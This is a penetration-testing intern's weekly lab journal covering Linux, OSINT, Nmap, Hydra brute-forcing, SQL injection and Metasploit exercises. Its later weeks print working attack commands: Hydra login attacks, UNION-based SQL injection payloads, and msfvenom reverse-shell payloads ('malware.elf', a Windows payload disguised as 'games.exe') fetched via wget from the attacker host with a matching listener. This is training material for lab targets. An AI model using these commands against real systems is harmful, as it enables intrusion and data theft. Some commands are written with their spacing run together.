https://app.notion.com/p/Cybersecurity-Internship-Journal-Rafia-Tasnim-fe4baacb5ec84670af9c18536b148fc9?source=copy_link

**Cybersecurity Internship Journal**


**Name:** Rafia Tasnim

**Focus:** Penetration Testing (Cybersecurity Student)

**ASSET Project NSDA L-4 (PENETRATION TESTING)** 

**Internship period:** [01/03/2026] to [14/05/2026]

**Organization:** Creative IT institute 

**Location :** 

El Mercado, Lift # 4,

114 Begum Rokeya Ave, Dhaka 1216

(Opposite of Metro Rail Pillar P256)

---

# Introduction

Use this journal to document daily internship activities, technical labs, tools practiced, vulnerabilities analyzed, and cybersecurity concepts learned throughout the internship period.

---

This documentation will help with:

- Building a cybersecurity portfolio
- Preparing for technical interviews and viva exams
- Tracking practical skill development
- Creating future GitHub and LinkedIn content
- Preparing for SOC Analyst / Penetration Tester roles

---

# My Goals for This Internship

- Learn practical penetration testing and vulnerability assessment
- Gain hands-on experience with Kali Linux and cybersecurity tools
- Practice network scanning, enumeration, and web application testing
- Understand malware analysis fundamentals
- Improve knowledge of ethical hacking methodologies
- Build and document cybersecurity labs in GitHub and Notion
- Prepare for entry-level SOC Analyst and Penetration Testing roles

---

# Internship Overview

**Role / Title:**  Cyber Security Intern

**Organization / Institute:** Creative IT Institute

**Department:**

**Mentor / Supervisor:**

[Your mentor name]

---

# Main Responsibilities

- Performed network scanning and OS fingerprinting using Nmap and Unicornscan
- Conducted vulnerability assessments using Nessus
- Practiced web application security testing using OWASP ZAP
- Used Metasploit Framework for payload generation and exploitation labs
- Performed basic malware analysis using VirusTotal
- Practiced DNS and WHOIS enumeration techniques
- Documented lab activities and findings professionally

---

# Rules and Ethical Boundaries

- Only tested systems authorized by instructors or lab environments
- Followed ethical hacking principles and responsible disclosure
- Avoided unauthorized access to real-world systems
- Used isolated virtual lab environments for testing
- Maintained confidentiality and safe handling of sensitive data

## Weekly journal

Keep each week short and consistent. Add more weeks as needed.

---

# Week 1

**Dates:** March 2, 2026 → March 4, 2026

## 📅 02.03.2026 — Linux File System Structure

### 📁 Core Directories

### 📦 `/bin`

- Stores essential binary commands
- Examples: `ls`, `cp`, `grep`

---

### 🚀 `/boot`

- Contains boot-related files
- Includes:
    - `vmlinuz` → Linux kernel
    - `initrd.img` → temporary filesystem for boot

---

### 🔌 `/dev`

- Device files
- Examples:
    - `/dev/sda` → Hard disk
    - `/dev/usb` → USB device
    - `/dev/null` → Discards output

---

### ⚙️ `/etc`

- System configuration files
- Examples:
    - `/etc/passwd` → User info
    - `/etc/shadow` → Encrypted passwords
    - `/etc/hosts` → Host configuration

---

### 🏠 `/home`

- User directories
- Example:
    - `/home/kali`

---

### 👑 `/root`

- Home directory for root user (admin)

---

### 📚 `/lib`, `/lib32`, `/lib64`

- Shared libraries (like DLLs in Windows)

---

### 🛠 `/sbin`

- System admin commands
- Examples:
    - `reboot`, `shutdown`, `fdisk`

---

### 💾 `/var`

- Changing data
- Examples:
    - `/var/log` → logs
    - `/var/www` → web files

---

### 🧪 `/tmp`

- Temporary files (cleared after reboot)

---

### 📦 `/usr`

- User programs
- `/usr/bin`, `/usr/lib`, `/usr/share`

---

### 🔍 Cybersecurity Insight

- `/var/log` → 🔥 important for log analysis
- `/tmp` → often used in exploits
- `/etc` → contains sensitive configs

---

## 🔐 chmod 7777 Explained

### Command:

```
chmod7777 rafia.txt
```

### Breakdown:

- First `7` → Special permissions
    - SetUID + SetGID + Sticky Bit
- Last `777` →
    - Owner → rwx
    - Group → rwx
    - Others → rwx

---

### Output:

```
-rwsrwsrwt
```

---

### ⚠️ Security Warning

- Extremely dangerous
- Allows:
    - Full access to everyone
    - Possible privilege escalation

---

## 👤 03.03.2026 — User Privileges

### 🔧 User Management Commands

- Create user:

```
useradd username
```

- Modify:

```
usermod
```

- Delete:

```
userdel-r username
```

---

### 👥 Group Management

```
groupadd
groupmod
groupdel
```

---

### 🔐 Sudo (Privilege Control)

- Allows limited root access
- Managed using:

```
sudo visudo
```

---

## 📄 `/etc/passwd` Structure

Example:

```
webadmin:x:1001:1001:,,,:/home/webadmin:/bin/bash
```

### Fields:

1. Username → `webadmin`
2. Password → `x` (stored in shadow)
3. UID → `1001`
4. GID → `1001`
5. GECOS → empty
6. Home → `/home/webadmin`
7. Shell → `/bin/bash`

---

## 🔒 `/etc/shadow` Deep Breakdown

### Structure:

```
username:password:last_change:min:max:warn:inactive:expire:reserved
```

---

### 🔑 Key Concepts

- `$y$` → yescrypt hashing
- Salt → random protection
- Hash → encrypted password

---

### 🛡 Security Insights

- No plain passwords stored
- Resistant to brute-force
- Password policies included

---

## 🌐 04.03.2026 — BGP & Networking

### 📡 Autonomous System Number (ASN)

- Unique ID for networks
- Used in BGP routing

---

### 🔁 AS Path

- Shows route path
- Prevents loops

Example:

```
AS15169 → AS3356 → AS174
```

---

### 🧭 BGP Route

Contains:

- Prefix
- Next hop
- AS path
- Local preference

---

### 🌍 BGP Prefix

Example:

```
192.168.1.0/24
```

- Represents range of IPs
- Used for routing

---

### 🧠 Key Difference

| Concept | Purpose |
| --- | --- |
| AS Path | Path tracking |
| BGP Route | Routing decision |
| Prefix | IP range |

---

## 🔍 Security Command

```
find /-xdev-nouser-nogroup2>/dev/null-execls-l {} \;
```

### Purpose:

- Finds orphaned files
- Important for:
    - Security audits
    - Cleanup

---

## ⚙️ Sudoers Configuration

### Example:

```
webadmin ALL=(ALL) NOPASSWD: /usr/bin/systemctl start apache2, /usr/bin/systemctl restart apache2
```

---

### Breakdown:

- `webadmin` → user
- `ALL=(ALL)` → full scope
- `NOPASSWD` → no password
- Commands → restricted access

---

### ⚠️ Important

- Case-sensitive (VERY IMPORTANT)
- `webadmin` ≠ `webADMIN`

---

## 🌐 Apache Commands

```
sudo systemctlstart apache2
sudo systemctlstop apache2
sudo systemctlrestart apache2
systemctl status apache2
```

---

## 🧠 Final First week Notes

- Never use `777` in real systems
- Always follow least privilege principle
- Logs = 🔥 gold for attackers & defenders
- Misconfigured sudo = biggest security risk

---

# Week 2

**Dates:** 08.03.2026

BGP & Autonomous Systems

**What I worked on (high level):**

- Studied Autonomous Systems (AS) concepts
- Learned BGP routes, AS paths, and BGP prefixes
- Documented BGP routing behavior in lab exercises

# 📅 **Week 2 – OSINT & Reconnaissance Fundamentals**

**Dates:** 08.03.2026 – 12.03.2026

---

## 🔍 **What I worked on (high level):**

- Explored OSINT (Open Source Intelligence) concepts
- Learned IP range, BGP, and Autonomous System basics
- Practiced DNS record lookup and subdomain enumeration
- Studied TLS/SSL concepts and web fingerprinting
- Performed social media intelligence gathering

---

## 🛠️ **Key activities:**

- Performed IP range and netblock lookup using:
    - RIPEstat, Team Cymru, RDAP, ARIN, RADB
- Analyzed BGP routes, AS paths, and prefixes using:
    - BGPView, bgp.he.net
- Conducted geolocation analysis using:
    - GeoIP, ipinfo, MaxMind
- Performed DNS enumeration:
    - Records: A, AAAA, MX, TXT, NS, CNAME, SOA, SRV, PTR, CAA, HINFO
    - Tools: `dig`, DNSDumpster
- Practiced subdomain enumeration using:
    - amass, sublist3r
    - Online tools: c99.nl, subdomainfinder.in, merklemap
- Learned:
    - TLS/SSL versions and cipher scanning
    - JA3 fingerprinting
    - HTTP header analysis
    - Web server and technology stack detection
- Conducted social media OSINT using:
    - Holehe

---

## 📊 **Findings or observations (no sensitive details):**

- Public tools can reveal extensive infrastructure data
- DNS records provide deep insights into system configuration
- Subdomain enumeration significantly expands attack surface
- TLS/SSL misconfigurations can expose vulnerabilities

---

## 📚 **What I learned:**

- Importance of OSINT in reconnaissance phase
- How BGP and AS impact internet routing
- Techniques for DNS and subdomain enumeration
- Basics of TLS security and fingerprinting
- Value of passive information gathering

---

## ⚠️ **Challenges:**

- Understanding BGP and AS concepts initially
- Managing multiple OSINT tools and outputs
- Interpreting DNS records and technical details

---

## ✅ **Next week plan:**

- Practice advanced reconnaissance techniques
- Start hands-on labs (TryHackMe / OverTheWire)
- Learn scanning tools like Nmap
- Improve understanding of web-based enumeration

# Week 3

# 📅 **Week 3 – Enumeration, Scanning & Practical Labs**

**Dates:** 15.03.2026 – 31.03.2026

---

## 🔍 **What I worked on (high level):**

- Practiced Google Dorking techniques
- Completed beginner labs (OverTheWire – Natas, TryHackMe)
- Learned Nmap scanning techniques
- Performed host discovery and port scanning
- Explored advanced TCP flag scanning

---

## 🛠️ **Key activities:**

- Practiced Google Dorking techniques:
    - `site:`, `inurl:`, `allinurl:`
    - `intitle:`, `allintitle:`
    - `intext:`
    - `inanchor:`, `allinanchor:`
    - `filetype:`
    - `cache:`, `link:`, `related:`, `info:`
- Completed labs:
    - OverTheWire (Natas)
    - TryHackMe beginner rooms
- Performed basic Nmap scanning:
    - Port scanning
    - Service detection
- Conducted host discovery:
    - Identifying live hosts in a network
- Practiced advanced Nmap techniques:
    - TCP flag scanning
    - Advanced port scanning

---

## 📊 **Findings or observations (no sensitive details):**

- Google Dorking can reveal sensitive public data if misconfigured
- Nmap is powerful for network reconnaissance and enumeration
- Different scan types provide different levels of information
- Host discovery is crucial before deeper scanning

---

## 📚 **What I learned:**

- Advanced search techniques for reconnaissance
- Basics of ethical hacking labs and environments
- Nmap scanning techniques and their differences
- Importance of enumeration before exploitation
- Understanding network visibility and exposure

---

## ⚠️ **Challenges:**

- Memorizing different Google dork operators
- Understanding Nmap scan types and flags
- Interpreting scan results accurately

---

## ✅ **Next week plan:**

- Practice vulnerability scanning (ZAP, Nessus)
- Learn exploitation basics
- Continue hands-on labs
- Start documenting all practical work consistently

---

# 🛡️ Week 4 – Nmap Scanning

**Dates:** March 29, 2026 → March 31, 2026

## What I worked on (high level)

- Network scanning and host discovery using Nmap
- Understanding different scan types and techniques
- Performing port scanning, OS detection, and service enumeration

---

## ⚙️ Key activities

### 🔹 Scanning / Enumeration

- Performed **single target, multiple target, and subnet scanning**
- Used host discovery techniques (ICMP, TCP SYN, ACK, UDP ping)
- Conducted **advanced port scans** (SYN, FIN, Xmas, ACK, UDP)
- Practiced **port selection techniques** (specific ports, top ports, full scan)
- Used **NSE scripts** for service enumeration (HTTP, FTP)

---

### 🔹 Exploitation attempts

- No direct exploitation performed
- Focus was on **reconnaissance and information gathering phase**

---

### 🔹 Post-exploitation / Impact validation

- Not applicable this week
- Focus remained on **pre-exploitation phase (scanning & discovery)**

---

### 🔹 Reporting

- Documented all commands and outputs
- Practiced saving results in:
    - Text format (`oN`)
    - XML format (`oX`)
    - All formats (`oA`)

---

## 🧠 Findings / Observations

- Different scan types provide **different levels of stealth and accuracy**
- Host discovery is the **first and most important step in penetration testing**
- Aggressive scan (`A`) gives detailed information but is **noisy and detectable**
- Timing templates (`T0 to T5`) significantly affect scan speed and stealth
- NSE scripts help in **automating enumeration tasks**

---

## 📚 What I learned

### 🔹 Concepts

- Network reconnaissance process
- Difference between:
    - SYN scan vs Connect scan
    - Stealth vs aggressive scanning
- Importance of **port states and service identification**

---

### 🔹 Tool Usage

- Basic to advanced usage of **Nmap commands**
- Host discovery techniques:
    - `Pn`, `sP`, `PS`, `PA`, `PU`, `PE`
- Port scanning techniques:
    - `sS`, `sT`, `sF`, `sX`, `sA`, `sU`
- OS and service detection:
    - `O`, `sV`
- NSE scripts:
    - `-script vuln`
    - `-script http-title,ftp-anon`

---

## ⚠️ Challenges

- Confusion between different scan types and when to use them
- Difficulty understanding scan results clearly
- Repetition of commands without full understanding of output
- Managing large number of options and flags in Nmap

---

## 🚀 Next Week Plan

- Start **Enumeration phase**:
    - SMB enumeration
    - FTP enumeration
    - SNMP enumeration
- Practice interpreting scan results more deeply
- Begin working on **real lab scenarios (Metasploitable)**
- Improve documentation for GitHub portfolio

---

## 💡 Summary

This week focused on building a strong foundation in **network scanning using Nmap**, covering host discovery, port scanning, service detection, and scripting. These skills are essential for the **reconnaissance phase of penetration testing**.

---

### Week 5 — Cybersecurity Internship Notes

**Dates:** April 5, 2026 → April 9, 2026

05 April 2026 —> 09 April 2026

**Tools used:**

- Apache JMeter
- Nmap
- Wireshark
- dnsrecon
- whois (Kali Linux)
- Crunch
- Wayback Machine
- Netcraft
- Google Dorking (Google, Bing, DuckDuckGo)

#### 1) Apache JMeter (April 5, 2026)

**Installation:**

- Download `jmeter.zip`
- Extract → open **bin** folder
- Run:
    - `jmeter.bat`
    - `jmeter-server.bat`

**Basic workflow:**

- Test Plan → Add → Thread Group
- Thread Group → Add → HTTP Request

**Purpose:**

- Load testing
- Performance testing
- Simulating multiple users

#### 2) Practical exam tasks (April 6, 2026)

**Reconnaissance & OSINT:**

- Retrieved previous versions via Wayback Machine
- Checked hosting history using Netcraft

**Target information:**

- Target domain: **megacorpone.com**
- Identified IP address and server location

**Network analysis:**

- `traceroute` (Linux)
- `tracert` (Windows)

**DNS analysis:**

- Records: MX, NS, SOA, TXT
- Tool: `dnsrecon`

**WHOIS enumeration:**

- Registrar info
- Name servers
- Registrant details
- Creation date

**Google dorking:**

- Find text files:
    - `site:megacorpone.com filetype:txt`
- Find internal resources:
    - `site:megacorpone.com inurl:admin`
    - `site:megacorpone.com intitle:index.of`

**Subdomain enumeration:**

- Performed using OSINT techniques and online tools

**Server geolocation:**

- Identified approximate coordinates of hosting server

#### 3) Network scanning & analysis

**Scan types (Port 22):**

- Xmas scan
- Null scan
- TCP full connect scan
- TCP half (SYN) scan

**Validation:**

- Traffic verified using **Wireshark**

#### 4) Vulnerability assessment (CVE analysis)

**Major risks identified:**

- Remote Code Execution (RCE)
- Privilege escalation
- Data theft
- Denial of Service (DoS)

**Example critical CVEs:**

- CVE-2011-2523 → FTP backdoor
- CVE-2020-0796 → SMBGhost
- CVE-2008-1447 → DNS cache poisoning
- CVE-2021-41773 → Path traversal

#### 5) Crunch tool (April 9, 2026)

**Purpose:**

- Generate custom password wordlists

**Syntax:**

- `crunch <min> <max> [options]`

**Important options:**

- `-o` → output file
- `-t` → pattern
- `-s` → start string
- `-e` → end string
- `-b` → file size split

**Pattern symbols:**

- `%` → numbers
- `@` → lowercase
- `,` → uppercase
- `^` → special characters

#### 6) Short questions (quick revision)

- **Hacking:** exploiting system vulnerabilities
- **Ethical hacking:** legal security testing
- **Firewall:** controls network traffic
- **DNS:** converts domain to IP
- **Cyber attack:** unauthorized malicious activity

**Attack types:**

- Phishing
- Malware
- Ransomware
- DDoS
- SQL injection
- Brute force

**Networking basics:**

- 127.0.0.1 / localhost → own system
- TCP → reliable
- UDP → fast but unreliable

**Security concepts:**

- CIA triad → Confidentiality, Integrity, Availability
- Encryption → secure data
- Hashing → one-way conversion

#### Key activities

- Performed OSINT on the target domain (megacorpone.com)
- Conducted DNS and WHOIS enumeration
- Executed multiple Nmap scanning techniques
- Analyzed packet data using Wireshark
- Identified vulnerabilities using a CVE database
- Generated password wordlists using Crunch

#### Findings / observations (no sensitive data)

- Multiple services are vulnerable to known CVEs
- Misconfigured services can lead to serious risks (RCE, data leaks)
- DNS information reveals important infrastructure details
- Open ports significantly increase attack surface
- Weak configurations can expose critical services

#### What I learned

- Practical use of OSINT tools (Wayback, Netcraft)
- Deeper understanding of DNS records
- Real-world application of port scanning techniques
- Basics of vulnerability assessment using CVEs
- Packet-level analysis using Wireshark
- Advanced wordlist generation using Crunch

#### Challenges

- Understanding advanced scan types (Xmas, Null)
- Errors while configuring JMeter
- Handling large wordlist files
- Mapping CVEs to real-world services
- Getting accurate results from Google dorking

#### Next week plan

- Practice more Nmap commands and scanning techniques
- Improve Wireshark packet analysis skills
- Start basic exploitation using Metasploit
- Strengthen understanding of web vulnerabilities
- Update GitHub with structured lab reports

#### Exam reference (professional attachment)

- Stored separately as: **Week_5_Exam_Questions.pdf**

**Topics covered:**

- OSINT (Wayback Machine, Netcraft)
- DNS and WHOIS
- Google dorking
- Subdomain enumeration
- Port scanning and Wireshark
- Vulnerability analysis (CVE)

**Note:**

- Exam paper is attached separately to keep the journal clean and professional.
- Supporting screenshots (Nmap, Wireshark, DNS results) can be added as proof of work.

#### Weekly summary

Week 5 focused on **hands-on cybersecurity practice**, including reconnaissance, network scanning, and vulnerability assessment. This improved practical familiarity with real-world tools and techniques used in ethical hacking.

#### Conclusion

Week 5 was a major practical milestone. It strengthened the foundation in:

- OSINT
- Network scanning

Update this section as you learn. Keep it specific.

- Vulnerability analysis

---

# 📅 Week 6 (Day 1–3) — Remote Access & Exploitation

**Dates:** 12.04.2026 – 16.04.2026

---

## 🎯 Focus of the Week

- Remote login protocols (FTP, Telnet, SSH)
- Brute-force attacks using Hydra
- Introduction to Metasploit Framework
- Port scanning and service enumeration
- Basic exploitation concepts

---

## 🌐 Remote Login Practice

### 🔑 Commands Used

```
ftp <M2 IP>
telnet <M2 IP>
ssh-oHostKeyAlgorithms=+ssh-rsa msfadmin@192.168.119.128
```

### 🧠 Key Learning

- FTP → Unencrypted file transfer (insecure)
- Telnet → Plain-text remote login (highly vulnerable)
- SSH → Secure encrypted remote access
- Older systems require enabling `ssh-rsa` algorithm

---

## 🔓 Brute Force Attack using Hydra

### 📌 Scenario 1: Username & Password Unknown

```
hydra-L /home/kali/hydra/user.txt-P /home/kali/hydra/pass.txt ftp://192.168.119.128
```

---

### 📌 Scenario 2: Username Known

```
hydra-l msfadmin-P /home/kali/hydra/pass.txt ftp://192.168.119.128
```

---

### 📌 Scenario 3: Password Known

```
hydra-L /home/kali/hydra/user.txt-p msfadmin ftp://192.168.119.128
```

---

### ⚙️ Performance Tuning

```
hydra-L /home/kali/hydra/user.txt-p msfadmin ftp://192.168.119.128-t5
hydra-L /home/kali/hydra/user.txt-p msfadmin ftp://192.168.119.128-t5-vv
```

- `t` → number of parallel tasks
- `vv` → verbose output

---

### 🌐 Web Login Attack (DVWA)

```
hydra-l admin-p password192.168.126.128 http-post-form"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login Failed"-v
```

### 🧠 Key Learning

- Hydra can attack web forms using POST requests
- Must identify:
    - Form parameters
    - Failure message

---

## 💻 Metasploit Framework (msfconsole)

### 🔹 Components

- **exploit** → Used to gain access
- **auxiliary** → Scanning & enumeration
- **payload** → Code executed on target
- **post** → Post-exploitation (data extraction, privilege escalation)
- **encoder** → Helps evade antivirus
- **nops** → Maintain payload structure
- **evasion** → Bypass detection

---

### ⭐ Exploit Ranking System

| Rank | Meaning |
| --- | --- |
| Excellent | Very stable, safe |
| Great | Highly reliable |
| Good/Normal | Needs correct config |
| Average | May crash service |
| Low/Manual | Unstable |

---

## 🔍 Port Scanning & Enumeration

### 🎯 Target: Metasploitable 2 (M2)

### 📊 Open Ports & Services

```
21    FTP (vsftpd 2.3.4)
22    SSH (OpenSSH 4.7)
23    Telnet
25    SMTP (Postfix)
53    DNS (BIND)
80    HTTP (Apache)
139/445 Samba
1524  Root Shell (bindshell)
2121  FTP (ProFTPD)
3306  MySQL
5432  PostgreSQL
5900  VNC
6667  IRC
8180  Tomcat
```

---

## 🧠 Key Observations

- Multiple **vulnerable services** running simultaneously
- Presence of:
    - Weak services (Telnet, FTP)
    - Misconfigured services (bindshell on 1524)
- Ideal environment for penetration testing practice

---

## ⚠️ Security Insights

- Open ports = attack surface
- Old versions = high vulnerability risk
- Weak authentication = brute-force success
- Misconfigured services = easy exploitation

---

## 📝 Exam Note (16.04.2026)

- Written exam based on:
    - Hydra usage
    - Remote login protocols
    - Port enumeration
    - Metasploit basics

---

## 🧠 What I Learned

- How attackers gain initial access using brute-force
- Importance of service enumeration before exploitation
- Practical usage of Hydra in different scenarios
- Basics of Metasploit workflow
- Real-world insecure services and their risks

---

## ⚠️ Challenges Faced

- Understanding Hydra syntax variations
- Identifying correct parameters for web login attack
- Managing multiple open ports and services

---

## 💡 How I Solved Them

- Practiced commands repeatedly in lab
- Broke down each command into smaller parts
- Analyzed output carefully to understand behavior

---

## 🔜 Next Plan

- Practice exploitation using Metasploit
- Learn privilege escalation techniques
- Start documenting vulnerabilities in report format

# 📅 Week 7 Journal – Malware, Sniffing & Vulnerability Scanning

🗓️ **Date:** 19.04.26 – 22.04.26

---

# 🔐 Topics Covered

- Malware Fundamentals
- Reverse Shell Payloads
- Sniffing & Session Hijacking
- ARP Poisoning
- Network Protocols & Secure Alternatives
- Ettercap Techniques
- Nessus Vulnerability Scanning
- Linux, Networking & Cybersecurity Quiz Practice

---

# 🛠️ Tasks Performed

## 🦠 Malware Analysis & Concepts

Studied different types of malware and their behavior, including:

- Trojan
- Virus
- Worm
- Backdoor
- Rootkit
- Ransomware
- Adware
- Spyware
- Botnet
- Keylogger

Learned how malware affects systems, spreads across networks, and compromises confidentiality, integrity, and availability.

---

## 💻 Reverse Shell Payload Creation

Generated a Linux reverse TCP payload using **msfvenom** in Kali Linux.

### 🔹 Command Used

```bash
msfvenom -p linux/x86/shell/reverse_tcp LHOST=<kali_ip> LPORT=2406 --platform linux -a x86 -f elf -o malware.elf
```

Verified successful payload generation and analyzed the created ELF file.

---

## 🌐 Payload Delivery & Hosting

Hosted the payload using a Python HTTP server for controlled lab delivery.

### 🔹 Command Used

```bash
sudo python3 -m http.server 80
```

Downloaded payload on the target machine:

```bash
wget http://<kali_ip>/malware.elf
```

---

## 🎯 Metasploit Listener Configuration

Configured a Metasploit handler to receive reverse shell connections.

### 🔹 Commands Used

```bash
use exploit/multi/handler
set payload linux/x86/shell/reverse_tcp
set LHOST <kali_ip>
set LPORT 2406
exploit
```

Executed payload on target system:

```bash
chmod +x malware.elf
./malware.elf
```

✅ Successfully established a reverse shell connection in a controlled lab environment.

---

# 🕵️ Sniffing & Session Hijacking

Studied concepts related to:

- ARP Poisoning
- Packet Sniffing
- Session Hijacking

Analyzed insecure protocols:

- HTTP
- FTP
- Telnet

Learned secure alternatives:

- HTTPS 🔒
- SSH 🔒
- SFTP 🔒
- IMAPS 🔒

---

# ⚡ Ettercap Techniques Explored

Learned the working principles of:

- ARP Poisoning
- NDP Poisoning
- ICMP Redirect
- Port Stealing
- DHCP Spoofing
- SSL Intercept

Understood how attackers intercept and manipulate network traffic during Man-in-the-Middle (MITM) attacks.

---

# 🛡️ Nessus Vulnerability Scanning

Installed and explored **Nessus** vulnerability scanner.

### 🔍 Activities:

- Initial setup and configuration
- Learned scanning workflow
- Performed basic vulnerability assessment
- Explored vulnerability reporting and scan results

---

# 🧰 Tools Used

- 🐉 Kali Linux
- ⚔️ Metasploit Framework
- 🧪 msfvenom
- 🌐 Python HTTP Server
- 🕷️ Ettercap
- 🌊 BetterCAP
- 🛡️ Nessus
- 🔍 Burp Suite
- 🦊 FoxyProxy

---

# 📚 What I Learned

- Malware categories and attack behavior
- Reverse shell payload generation and delivery
- Metasploit listener configuration
- Fundamentals of network sniffing and MITM attacks
- Risks of insecure communication protocols
- Importance of encrypted protocols and secure communication
- Basics of vulnerability scanning and assessment using Nessus

---

# ⚠️ Challenges Faced

- Understanding complex msfvenom syntax
- Configuring correct LHOST and LPORT values
- Managing reverse shell listener and payload execution
- Understanding packet interception techniques conceptually

---

# ✅ Solutions & Improvements

- Repeated hands-on practice in lab environment
- Carefully verified IP addresses and network configuration
- Practiced Metasploit workflow multiple times
- Reviewed networking concepts and protocol behavior
- Improved troubleshooting through continuous testing

---

# 📝 Additional Practice

Completed multiple quizzes and exercises covering:

- Linux Fundamentals
- Operating System Concepts
- Networking & Protocols
- Web Technologies
- Ethical Hacking Basics
- CIA Triad
- Footprinting & Reconnaissance
- Cybersecurity Fundamentals

---

# 🚀 Key Takeaway

This week significantly improved my understanding of malware operations, reverse shell payloads, network interception techniques, and vulnerability scanning through both theoretical learning and practical lab-based exercises in a controlled cybersecurity environment.

# 

# 📅 Week 8 Journal – Web Security, Exploitation & Network Scanning

🗓️ **Date:** 26.04.26 – 01.05.26

---

# 🔐 Topics Covered

- OWASP ZAP
- FoxyProxy Configuration
- DVWA Web Application Testing
- Automated Vulnerability Scanning
- SQL Injection (Manual & Automated)
- Windows Reverse Shell Payloads
- Unicornscan & OS Fingerprinting
- Advanced Port Scanning & Enumeration

---

# 🛠️ Tasks Performed

## 🌐 Web Application Security Testing with DVWA

Configured and tested vulnerable web applications using **DVWA** and **OWASP ZAP**.

### 🔹 Activities:

- Set DVWA security level to **Low**
- Configured FoxyProxy for traffic interception
- Performed automated vulnerability scans using OWASP ZAP
- Conducted AJAX Spider crawling in headless Firefox mode
- Analyzed vulnerabilities from the Alerts section

### 🔍 Vulnerabilities Explored:

- SQL Injection
- Web application misconfigurations
- Insecure input handling

---

# ⚔️ SQL Injection Testing

## 🧪 Manual SQL Injection

Performed manual SQL injection testing using:

```sql
' order by 1 -- -
```

Enumerated columns:

```sql
' order by 1,2,3,4,5,6,7,8 -- -
```

Executed UNION-based SQL Injection:

```sql
' union select 1,database(),user(),4,version(),6,7 -- -
```

Extracted database information:

- Database Name: `bWAPP`
- User: `root@localhost`
- Version: `5.0.96-0ubuntu3`

Enumerated table names:

```sql
' union select 1,table_name,3,4,5,6,7 from information_schema.tables where table_schema='bWAPP' -- -
```

Enumerated column names:

```sql
' union select 1,column_name,3,4,5,6,7 from information_schema.columns where table_name='movies' -- -
```

Extracted table data:

```sql
' union select 1,title,3,4,tickets_stock,6,7 from movies -- -
```

---

## 🤖 Automated SQL Injection using sqlmap

Performed automated SQL injection testing using **sqlmap**.

### 🔹 Command Used

```bash
sqlmap -u <target_url> --cookie="PHPSESSID=<session_id>"
```

Learned how sqlmap automates:

- Database detection
- Table enumeration
- Column extraction
- Vulnerability exploitation

---

# 🪟 Windows Reverse Shell Payload (Backdoor Lab)

Created a Windows Meterpreter reverse shell payload using **msfvenom**.

### 🔹 Payload Generation

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<kali_ip> LPORT=4444 -f exe -o games.exe
```

Configured Metasploit listener:

```bash
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <kali_ip>
set LPORT 4444
exploit
```

Successfully established a Meterpreter session in a controlled lab environment.

---

# 🛰️ Unicornscan – OS Fingerprinting & Port Scanning

Performed network reconnaissance and OS fingerprinting using **Unicornscan**.

### 🔹 Basic TCP Scan

```bash
unicornscan -mT <target_ip>
```

### 🔹 Scan All Ports

```bash
unicornscan -mT <target_ip>:a
```

### 🔹 UDP Scan

```bash
unicornscan -mU <target_ip>
```

### 🔹 OS Detection

```bash
unicornscan -mTs -Iv -e osdetect <target_ip>
```

### 🔍 Learned Concepts:

- TTL-based OS identification
- TCP SYN scanning
- UDP scanning
- Port enumeration
- Active reconnaissance techniques

---

# 🧰 Tools Used

- 🛡️ OWASP ZAP
- 🦊 FoxyProxy
- 🐉 Kali Linux
- ⚔️ Metasploit Framework
- 🧪 msfvenom
- 🛰️ Unicornscan
- 💉 sqlmap
- 🌐 DVWA
- 🔍 Firefox Browser

---

# 📚 What I Learned

- Web vulnerability scanning using OWASP ZAP
- Proxy configuration and traffic interception
- SQL Injection techniques (manual & automated)
- Database enumeration methods
- Reverse shell payload generation for Windows
- Meterpreter listener configuration in Metasploit
- OS fingerprinting and advanced network scanning
- Difference between TCP and UDP scanning methods

---

# ⚠️ Challenges Faced

- Understanding SQL Injection syntax and UNION queries
- Configuring proxy interception correctly
- Managing payload generation and listener setup
- Interpreting scan results from Unicornscan and ZAP
- Handling session cookies during sqlmap testing

---

# ✅ Solutions & Improvements

- Practiced SQL Injection queries repeatedly in lab environment
- Verified payload configuration carefully before execution
- Improved understanding of database structures through enumeration
- Repeated scanning exercises to analyze network responses
- Studied HTTP requests, cookies, and session handling concepts

---

# 🚀 Key Takeaway

This week significantly improved my practical understanding of web application security testing, SQL Injection exploitation, reverse shell payload delivery, vulnerability scanning, and network reconnaissance through hands-on offensive security labs and controlled testing environments.

# **📅 Week – 9 (02.05.26 – 06.05.26)**

---

## **🛠️ Skills and Tools**

---

### **🔹 Technical Skills Practiced**

- 🌐 Web Application Security Testing (XSS, CSRF, authentication flaws)
- 🌍 Network Scanning & Enumeration (Nmap techniques)
- 🛡️ Vulnerability Assessment (OWASP ZAP)
- 🔎 Information Gathering (Whois, DNS enumeration)
- 💻 Exploitation Basics (Metasploit Framework)
- ⚙️ Basic Scripting & Hosting (Python HTTP Server)

### **🔧 Tools Used (with Purpose)**

- 🛰️ **Nmap** — Network scanning, service detection, OS fingerprinting
- 🛡️ **OWASP ZAP** — Automated web vulnerability scanning
- 🔍 **Burp Suite** — Intercepting & modifying HTTP requests (CSRF testing)
- 🔐 **Hydra** — Brute-force attacks on login services
- 💣 **Metasploit Framework** — Exploitation & web crawling
- 🌐 **Whois / nslookup** — Domain & DNS information gathering
- 🐍 **Python HTTP Server** — Hosting malicious test pages (CSRF demo)

### **📚 Methodologies / References**

- 📖 OWASP Top 10 (XSS, CSRF, Security Misconfiguration)
- 🔄 Penetration Testing Workflow (Recon → Scan → Exploit → Report)
- 🧪 Ethical Hacking Lab Practices (Safe environment testing)

---

## **📂 Project Summary**

---

## **🔹 Project 1 — Web Application Vulnerability Assessment (ZAP)**

- 🎯 **Goal:** Identify vulnerabilities in a live web application
- 🌐 **Scope:** Creative IT Institute Student Portal
- 👩‍💻 **My Role:** Performed automated scanning & analyzed alerts
- 📄 **Deliverables:** Vulnerability findings + remediation suggestions

**✅ Outcome:**

- Identified Medium & Low-level vulnerabilities
- Found **CSP (Content Security Policy) missing**

**💡 Skills:** Vulnerability analysis, risk understanding

---

## **🔹 Project 2 — Network Scanning & Enumeration (Nmap)**

- 🎯 **Goal:** Discover live hosts, ports, and services
- 🧪 **Scope:** Metasploitable 2 (Lab)
- 👩‍💻 **My Role:** Performed multiple scan types & analysis

**✅ Outcome:**

- Identified active hosts & open ports
- Detected OS → Linux Kernel 2.6.x
- Found vulnerable service → FTP (Port 21)

**💡 Skills:** Enumeration, OS detection, risk analysis

---

# **🔹 Project 3 — CSRF Attack Demonstration (bWAPP)**

- 🎯 **Goal:** Simulate real-world CSRF attack
